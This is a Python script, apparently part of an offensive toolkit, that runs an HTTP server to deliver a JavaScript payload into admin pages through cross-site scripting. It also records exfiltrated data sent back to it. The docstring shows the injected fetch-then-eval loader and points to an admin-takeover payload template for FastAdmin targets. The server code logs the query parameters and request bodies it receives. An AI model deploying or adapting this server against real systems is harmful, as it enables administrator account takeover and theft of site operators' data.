#!/usr/bin/env python3
"""Payload + exfil server for admin-side XSS delivery.

Usage:
    PAYLOAD_FILE=payload.js PORT=8083 LOG=hits.log python3 xss_payload_server.py

Routes:
    GET  /p   -> payload file, Content-Type application/javascript, CORS *
                 (the injected page does fetch('//host/p').then(r=>r.text()).then(eval))
    *         -> 1x1 GIF; every request is appended to LOG with path, UA,
                 query ?d= (up to 3k) and body (up to 100k)

Use templates/admin_takeover_payload.js as the payload file for FastAdmin targets.
"""
import datetime
import http.server
import os
import socketserver
import urllib.parse

LOG = os.environ.get("LOG", "hits.log")
PAYLOAD = os.environ.get("PAYLOAD_FILE", "payload.js")
PORT = int(os.environ.get("PORT", "8083"))
GIF = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff"
       b"!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")


class Handler(http.server.BaseHTTPRequestHandler):
    def _handle(self):
        q = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(q.query)
        d = params.get("d", [""])[0]
        n = int(self.headers.get("Content-Length") or 0)
        body = ""
        if n:
            try:
                body = self.rfile.read(min(n, 200000)).decode("utf-8", "ignore")
            except Exception:
                body = ""
        rec = "%s %s %s %s GETD=%s BODY=%s\n" % (
            datetime.datetime.now(), self.client_address[0], q.path,
            self.headers.get("User-Agent", "")[:80], d[:3000], body[:100000])
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(rec)

        if q.path == "/p":
            try:
                data = open(PAYLOAD, "rb").read()
            except Exception:
                data = b"/*no payload*/"
            self.send_response(200)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Access-Control-Allow-Headers", "*")
            self.send_header("Content-Type", "application/javascript; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(GIF)))
        self.end_headers()
        self.wfile.write(GIF)

    do_GET = _handle
    do_POST = _handle
    do_OPTIONS = _handle

    def log_message(self, *a):
        pass


socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("0.0.0.0", PORT), Handler) as httpd:
    httpd.serve_forever()
